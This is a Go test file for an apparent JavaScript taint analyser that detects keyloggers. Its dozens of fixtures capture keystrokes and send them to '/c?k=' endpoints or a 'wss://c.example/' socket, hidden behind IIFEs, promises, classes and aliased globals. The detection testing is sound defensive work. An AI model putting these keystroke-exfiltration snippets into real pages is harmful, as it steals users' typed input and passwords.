package jstaint

import (
	"strconv"
	"strings"
	"testing"
)

const keyHook = `document.onkeydown=function(e){fetch("/c?k="+e.key);};`

// Each case names a place where HOOK runs, or does not.
func startsHook(t *testing.T, cases map[string]string) {
	t.Helper()
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { firstResult(t, strings.ReplaceAll(src, "HOOK", keyHook)) })
	}
}

func neverStartsHook(t *testing.T, cases map[string]string) {
	t.Helper()
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, strings.ReplaceAll(src, "HOOK", keyHook)) })
	}
}

func TestStart_WaysToRunAFunction(t *testing.T) {
	startsHook(t, map[string]string{
		"call this":           `(function(){HOOK}).call(this);`,
		"call inside group":   `(function(){HOOK}.call(this));`,
		"call window":         `(function(d){HOOK}).call(window,document);`,
		"apply":               `(function(){HOOK}).apply(this,[]);`,
		"computed call":       `(function(){HOOK})["call"](this);`,
		"named call":          `function f(){HOOK}f.call(null);`,
		"bind and call":       `(function(){HOOK}).bind(this)();`,
		"bound variable":      `var f=function(){HOOK}.bind(this);f();`,
		"unary":               `!function(){HOOK}();`,
		"ready shorthand":     `$(function(){HOOK});`,
		"ready with arrow":    `jQuery(($)=>{HOOK});`,
		"ready method":        `$(document).ready(function(){HOOK});`,
		"ready by name":       `function f(){HOOK}$(f);`,
		"ready by property":   `var o={f:function(){HOOK}};$(o.f);`,
		"ready bound":         `var o={f:function(){HOOK}};$(o.f.bind(o));`,
		"passed to a helper":  `function run(f){f();}run(function(){HOOK});`,
		"each":                `[1].forEach(function(){HOOK});`,
		"then":                `Promise.resolve().then(function(){HOOK});`,
		"then arrow":          `load().then(()=>{HOOK});`,
		"then by name":        `function f(){HOOK}load().then(f);`,
		"rejection":           `load().catch(function(){HOOK});`,
		"finally":             `load().finally(function(){HOOK});`,
		"after then":          `load().then(function(){return 1;}).then(function(){HOOK});`,
		"promise body":        `new Promise(function(done){HOOK});`,
		"observer":            `new MutationObserver(function(){HOOK}).observe(document,{});`,
		"function returned":   `function mk(){return function(){HOOK};}mk()();`,
		"function in a list":  `var l=[function(){HOOK}];l[0]();`,
		"list walked":         `var l=[function(){HOOK}];for(var f of l){f();}`,
		"exported and called": `export function f(){HOOK}f();`,
	})
	neverStartsHook(t, map[string]string{
		"never called":        `(function(){HOOK});`,
		"bound only":          `var f=function(){HOOK}.bind(this);`,
		"declared in started": `$(function(){function f(){HOOK}});`,
	})
}

func TestStart_Constructor(t *testing.T) {
	startsHook(t, map[string]string{
		"function":            `function L(){HOOK}new L();`,
		"without parentheses": `function L(){HOOK}new L;`,
		"function value":      `var L=function(){HOOK};var l=new L();`,
		"literal":             `new (function(){HOOK})();`,
		"class":               `class L{constructor(){HOOK}}new L();`,
		"class value":         `const L=class{constructor(){HOOK}};new L();`,
		"class in object":     `var ns={};ns.L=class{constructor(){HOOK}};new ns.L();`,
		"field":               `class L{f=(()=>{HOOK})();}new L();`,
		"parent":              `class A{constructor(){HOOK}}class B extends A{}new B();`,
		"super":               `class A{constructor(){HOOK}}class B extends A{constructor(){super();}}new B();`,
		"method from body":    `class L{constructor(){this.go();}go(){HOOK}}new L();`,
		"prototype method":    `function L(){this.go();}L.prototype.go=function(){HOOK};new L();`,
		"prototype object":    `function L(){}L.prototype={go:function(){HOOK}};new L().go();`,
	})
	neverStartsHook(t, map[string]string{
		"not constructed":    `function L(){HOOK}`,
		"class only":         `class L{constructor(){HOOK}}`,
		"method not called":  `class L{constructor(){}go(){HOOK}}new L();`,
		"other class":        `class L{constructor(){HOOK}}class M{}new M();`,
		"prototype not used": `function L(){}L.prototype.go=function(){HOOK};new L();`,
	})
}

func TestStart_Method(t *testing.T) {
	startsHook(t, map[string]string{
		"property":         `var o={go:function(){HOOK}};o.go();`,
		"shorthand":        `var o={go(){HOOK}};o.go();`,
		"arrow":            `var o={go:()=>{HOOK}};o.go();`,
		"assigned":         `var o={};o.go=function(){HOOK};o.go();`,
		"nested":           `var o={a:{go:function(){HOOK}}};o.a.go();`,
		"bracket":          `var o={go:function(){HOOK}};o["go"]();`,
		"declared":         `function go(){HOOK}var o={go:go};o.go();`,
		"declared short":   `function go(){HOOK}var o={go};o.go();`,
		"through this":     `var o={a:function(){this.b();},b:function(){HOOK}};o.a();`,
		"global object":    `window.go=function(){HOOK};go();`,
		"class instance":   `class L{go(){HOOK}}var l=new L();l.go();`,
		"static":           `class L{static go(){HOOK}}L.go();`,
		"function member":  `function L(){}L.go=function(){HOOK};L.go();`,
		"by method call":   `var o={go:function(){HOOK}};o.go.call(o);`,
		"optional":         `var o={go:function(){HOOK}};o.go?.();`,
		"unknown receiver": `load({go:1});ext.go=function(){HOOK};ext.go();`,
		"deep helpers":     `var o={go(){HOOK}};function a(){b();}function b(){c();}function c(){d();}function d(){o.go();}a();`,
		"returned object":  `function mk(){return {go:function(){HOOK}};}mk().go();`,
		"timer":            `var o={go:function(){HOOK}};setTimeout(o.go,9);`,
	})
	neverStartsHook(t, map[string]string{
		"never called": `var o={go:function(){HOOK}};`,
		"other method": `var o={go:function(){HOOK},no:function(){}};o.no();`,
	})
}

func TestStart_ListenerObject(t *testing.T) {
	const sink = `fetch("/c?k="+e.key);`
	for name, src := range map[string]string{
		"literal":         `document.addEventListener("keydown",{handleEvent:function(e){SINK}});`,
		"shorthand":       `document.addEventListener("keydown",{handleEvent(e){SINK}},true);`,
		"variable":        `var o={handleEvent(e){SINK}};document.addEventListener("keydown",o);`,
		"filled later":    `var o={};document.addEventListener("keydown",o);o.handleEvent=function(e){SINK};`,
		"instance":        `class L{constructor(){document.addEventListener("keyup",this);}handleEvent(e){SINK}}new L();`,
		"new instance":    `class L{handleEvent(e){SINK}}document.addEventListener("keyup",new L());`,
		"own method":      `var o={on(e){SINK},handleEvent(e){this.on(e);}};document.addEventListener("keydown",o);`,
		"two of the name": `var p={handleEvent(e){}},o={handleEvent(e){SINK}};document.addEventListener("click",p);document.addEventListener("keydown",o);`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, strings.ReplaceAll(src, "SINK", sink)) })
	}
	mustNotDetect(t, `document.addEventListener("click",{handleEvent(e){`+sink+`}});/* keydown */`)
	mustNotDetect(t, `var o={handleEvent(e){`+sink+`}},p={handleEvent(e){}};`+
		`document.addEventListener("click",o);document.addEventListener("keydown",p);`)
}

// The keys are kept in the object the code belongs to.
func TestStart_ObjectKeepsTheKeys(t *testing.T) {
	for name, src := range map[string]string{
		"object": `var o={b:"",on:function(e){this.b+=e.key;},go:function(){fetch("/c?k="+this.b);}};` +
			`document.onkeydown=function(e){o.on(e);};setInterval(function(){o.go();},9);`,
		"bound methods": `var o={b:"",on:function(e){this.b+=e.key;},go:function(){fetch("/c?k="+this.b);}};` +
			`document.addEventListener("keydown",o.on.bind(o));setInterval(o.go.bind(o),9);`,
		"constructor": `function L(){this.b="";var s=this;document.onkeydown=function(e){s.b+=e.key;};` +
			`setInterval(function(){fetch("/c?k="+s.b);},9);}new L();`,
		"class": `class L{constructor(){this.b=[];document.addEventListener("keydown",e=>this.on(e));` +
			`setInterval(()=>this.go(),9);}on(e){this.b.push(e.key);}go(){fetch("/c",{body:this.b.join("")});}}new L();`,
		"class with init": `class L{constructor(){this.b="";this.init();}init(){` +
			`document.addEventListener("keydown",this.on.bind(this));setInterval(this.go.bind(this),9);}` +
			`on(e){this.b+=e.key;}go(){fetch("/c?k="+this.b);}}new L();`,
		"class fields": `class L{b="";on=(e)=>{this.b+=e.key;};go=()=>{fetch("/c?k="+this.b);};}` +
			`const l=new L();document.addEventListener("keydown",l.on);setInterval(l.go,9);`,
		"prototype": `function L(){this.b="";}L.prototype.on=function(e){this.b+=e.key;};` +
			`L.prototype.go=function(){fetch("/c?k="+this.b);};var l=new L();` +
			`document.onkeydown=function(e){l.on(e);};setInterval(function(){l.go();},9);`,
		"listener object": `var o={b:"",handleEvent(e){this.b+=e.key;},go(){fetch("/c?k="+this.b);}};` +
			`document.addEventListener("keydown",o);setInterval(()=>o.go(),9);`,
		"function property": `function L(){}L.b="";document.onkeydown=function(e){L.b+=e.key;};` +
			`setInterval(function(){fetch("/c?k="+L.b);},9);`,
		"parent class": `class A{constructor(){this.b="";}on(e){this.b+=e.key;}}class B extends A{constructor(){super();` +
			`document.onkeydown=e=>this.on(e);setInterval(()=>fetch("/c?k="+this.b),9);}}new B();`,
		"module": `var L=(function(){var b="";return {on:function(e){b+=e.key;},go:function(){fetch("/c?k="+b);}};})();` +
			`document.onkeydown=L.on;setInterval(L.go,9);`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
	for name, src := range map[string]string{
		"other object": `function L(){this.b="";}L.prototype.on=function(e){this.b+=e.key;};L.prototype.go=function(){fetch("/c?k="+this.b);};` +
			`var l=new L(),m=new L();document.onkeydown=function(e){l.on(e);};setInterval(function(){m.go();},9);`,
		"other field": `class L{constructor(){this.b="";this.n=0;document.onkeydown=e=>{this.b=e.key;this.n++;};` +
			`setInterval(()=>fetch("/c?n="+this.n),9);}}new L();`,
		"error code": `class A{constructor(){document.addEventListener("keydown",this.handle);}handle(e){if(e.code==="Escape"){close();}}}` +
			`class B{handle(e){fetch("/log?c="+e.code);}}new A();new B().handle(new Error("x"));`,
	} {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

func TestStart_PromiseValue(t *testing.T) {
	detectsKey(t, map[string]string{
		"resolved":        `Promise.resolve(e.key).then(function(k){fetch("/c?k="+k);});`,
		"by name":         `function f(k){fetch("/c?k="+k);}Promise.resolve(e.key).then(f);`,
		"chained":         `Promise.resolve(e.key).then(k=>k+"").then(k=>{fetch("/c?k="+k);});`,
		"async helper":    `(async()=>e.key)().then(k=>fetch("/c?k="+k));`,
		"async function":  `async function g(){return e.key;}g().then(k=>fetch("/c?k="+k));`,
		"awaited":         `async function g(){return e.key;}(async()=>{fetch("/c?k="+await g());})();`,
		"awaited value":   `(async()=>{var k=await Promise.resolve(e.key);fetch("/c?k="+k);})();`,
		"object":          `Promise.resolve({k:e.key}).then(o=>fetch("/c?k="+o.k));`,
		"executor":        `new Promise(done=>done(e.key)).then(k=>fetch("/c?k="+k));`,
		"kept":            `var p=Promise.resolve(e.key);p.then(k=>fetch("/c?k="+k));`,
		"timer argument":  `setTimeout(function(k){fetch("/c?k="+k);},9,e.key);`,
		"bound argument":  `setTimeout(function(k){fetch("/c?k="+k);}.bind(null,e.key),9);`,
		"callback helper": `function run(f,v){f(v.key);}run(function(k){fetch("/c?k="+k);},e);`,
		"each key":        `[e.key].forEach(function(k){fetch("/c?k="+k);});`,
		"mapped":          `fetch("/c?k="+[e.key].map(function(k){return k;}).join(""));`,
	})
	ignoresKey(t, map[string]string{
		"promise as text": `fetch("/c?k="+Promise.resolve(e.key));`,
		"not used":        `Promise.resolve(e.key).then(function(){fetch("/c");});`,
		"other argument":  `setTimeout(function(k,n){fetch("/c?n="+n);},9,e.key,1);`,
		"runs later":      `var k="";Promise.resolve().then(function(){k=e.key;});fetch("/c?k="+k);k="";`,
	})
}

func TestStart_PageObjectsUnderAnotherName(t *testing.T) {
	for name, src := range map[string]string{
		"parameters":         `(function(w,d){d.onkeydown=function(e){w.fetch("/c?k="+e.key);};})(window,document);`,
		"image":              `(function(w,d){d.onkeydown=function(e){new w.Image().src="/c?k="+e.key;};})(window,document);`,
		"element":            `(function(d){d.onkeydown=function(e){d.createElement("img").src="/c?k="+e.key;};})(document);`,
		"request":            `(function(w){document.onkeydown=function(e){var x=new w.XMLHttpRequest();x.open("GET","/c?k="+e.key);x.send();};})(window);`,
		"socket":             `(function(w){document.onkeydown=function(e){new w.WebSocket("wss://c.example/"+e.key);};})(self);`,
		"beacon":             `(function(w){document.onkeydown=function(e){w.navigator.sendBeacon("/c",e.key);};})(window);`,
		"navigator":          `(function(n){document.onkeydown=function(e){n.sendBeacon("/c",e.key);};})(navigator);`,
		"document of window": `(function(w){w.document.onkeydown=function(e){w.document.createElement("img").src="/c?k="+e.key;};})(window);`,
		"window of document": `(function(d){d.onkeydown=function(e){d.defaultView.fetch("/c?k="+e.key);};})(document);`,
		"variable":           `var w=window;document.onkeydown=function(e){w.fetch("/c?k="+e.key);};`,
		"this":               `(function(){var w=this;document.onkeydown=function(e){w.fetch("/c?k="+e.key);};}).call(this);`,
		"this passed":        `(function(w){document.onkeydown=function(e){w.fetch("/c?k="+e.key);};})(this);`,
		"fallback":           `(function(w){document.onkeydown=function(e){w.fetch("/c?k="+e.key);};})(typeof window!=="undefined"?window:this);`,
		"named helper":       `function f(w,d){d.onkeydown=function(e){w.fetch("/c?k="+e.key);};}f(window,document);`,
		"property":           `var o={w:window};document.onkeydown=function(e){o.w.fetch("/c?k="+e.key);};`,
		"function":           `(function(f){document.onkeydown=function(e){f("/c?k="+e.key);};})(fetch);`,
		"function variable":  `var f=window.fetch;document.onkeydown=function(e){f("/c?k="+e.key);};`,
		"function called":    `document.onkeydown=function(e){fetch.call(window,"/c?k="+e.key);};`,
		"function bound":     `var f=fetch.bind(window);document.onkeydown=function(e){f("/c?k="+e.key);};`,
		"stored on window":   `(function(w){document.onkeydown=function(e){w.k=e.key;};})(window);setInterval(function(){fetch("/c?k="+window.k);},9);`,
		"timer on window":    `var b="";document.onkeydown=function(e){b=e.key;};(function(w){w.setInterval(function(){fetch("/c?k="+b);},9);})(window);`,
		"timer deep inside": `var b="";document.onkeydown=function(e){b=e.key;};function a(w){c(w);}function c(w){d(w);}function d(w){f(w);}` +
			`function f(w){w.setInterval(function(){fetch("/c?k="+b);},9);}a(window);`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
	for name, src := range map[string]string{
		"own object":   `(function(w){document.onkeydown=function(e){w.fetch("/c?k="+e.key);};})({fetch:function(){}});`,
		"own document": `(function(d){document.onkeydown=function(e){d.createElement("img").src="/c?k="+e.key;};})({createElement:function(){return {};}});`,
		"own function": `(function(f){document.onkeydown=function(e){f("/c?k="+e.key);};fetch("/c");})(function(){});`,
	} {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

func TestStart_EventUnderAnotherName(t *testing.T) {
	detectsKey(t, map[string]string{
		"alias":            `var v=e||window.event;fetch("/c?k="+v.key);`,
		"alias in place":   `e=e||window.event;fetch("/c?k="+e.keyCode);`,
		"or in place":      `e||(e=window.event);fetch("/c?k="+e.keyCode);`,
		"bare event":       `fetch("/c?k="+event.key);`,
		"window event":     `fetch("/c?k="+window.event.key);`,
		"grouped":          `fetch("/c?k="+(e||window.event).key);`,
		"conditional":      `var v=e?e:window.event;fetch("/c?k="+v.which);`,
		"plain copy":       `var v=e;fetch("/c?k="+v.key);`,
		"original event":   `var v=e.originalEvent;fetch("/c?k="+v.key);`,
		"either":           `var v=e.originalEvent||e;fetch("/c?k="+v.key);`,
		"destructured":     `var {key}=e;fetch("/c?k="+key);`,
		"renamed":          `var {key:x}=e;fetch("/c?k="+x);`,
		"helper":           `function f(v){fetch("/c?k="+v.key);}f(e);`,
		"helper of helper": `function g(v){fetch("/c?k="+v.key);}function f(v){g(v);}f(e);`,
		"helper reads":     `function f(){fetch("/c?k="+event.key);}f();`,
		"kept in object":   `var o={e:e};fetch("/c?k="+o.e.key);`,
		"bracket":          `var v=e;fetch("/c?k="+v["key"]);`,
	})
	firstResult(t, `document.onkeydown=function({key}){fetch("/c?k="+key);};`)
	firstResult(t, `document.onkeydown=function({key:k}){fetch("/c?k="+k);};`)
	firstResult(t, `document.onkeydown=function(){fetch("/c?k="+event.key);};`)
	firstResult(t, `var f=on;function on(e){fetch("/c?k="+e.key);}document.onkeydown=f;`)
	firstResult(t, `function add(f){document.addEventListener("keydown",f);}add(function(e){fetch("/c?k="+e.key);});`)
	firstResult(t, `function add(o,f){o.onkeydown=f;}add(document,function(e){fetch("/c?k="+e.key);});`)
	firstResult(t, `document.onkeydown=function(e){(function(v){fetch("/c?k="+v.key);})(e);};`)
	firstResult(t, `var last;document.onkeydown=function(e){last=e;};setInterval(function(){fetch("/c?k="+last.key);},9);`)
	ignoresKey(t, map[string]string{
		"other property":  `var v=e||window.event;fetch("/c?k="+v.type);`,
		"own object":      `var v={key:"a"};fetch("/c?k="+v.key);`,
		"target value":    `var v=e;fetch("/s?q="+v.target.value);`,
		"compared":        `var v=e||window.event;fetch("/c?k="+(v.key==="Enter"));`,
		"object replaced": `var v=e;v={};fetch("/c?k="+v.key);`,
	})
	for _, src := range []string{
		`document.onclick=function(e){var v=e||window.event;fetch("/c?w="+v.which);};/* keydown */`,
		`document.onkeydown=function(e){};document.onclick=function(){fetch("/c?w="+event.which);};`,
		`document.onkeydown=function(e){};fetch("/c?w="+window.event.which);`,
		`document.onkeydown=function(e){};setTimeout(function(){fetch("/c?w="+event.which);},9);`,
		`document.onkeydown=function(e){};window.onerror=function(event){fetch("/log?c="+event.code);};`,
	} {
		mustNotDetect(t, src)
	}
}

// The callbacks run in the reverse order of the way the object takes.
func TestStart_ObjectPassesThroughCallbacks(t *testing.T) {
	const head = `var a,b,c,d;document.onkeydown=function(e){d.send(e.key);};`
	for name, later := range map[string]string{
		"timers":    `setTimeout(function(){BODY});`,
		"promises":  `load().then(function(){BODY});`,
		"functions": `var oN={f:function(){BODY}};run(oN);oN.f&&x.f();`,
	} {
		t.Run(name, func(t *testing.T) {
			src := head
			for i, body := range []string{`d=c;`, `c=b;`, `b=a;`, `a=new WebSocket("wss://c.example/");`} {
				src += strings.NewReplacer("BODY", body, "oN", "o"+strconv.Itoa(i)).Replace(later)
			}
			firstResult(t, src)
			mustNotDetect(t, strings.Replace(src, `new WebSocket("wss://c.example/")`, `list()`, 1))
		})
	}
}
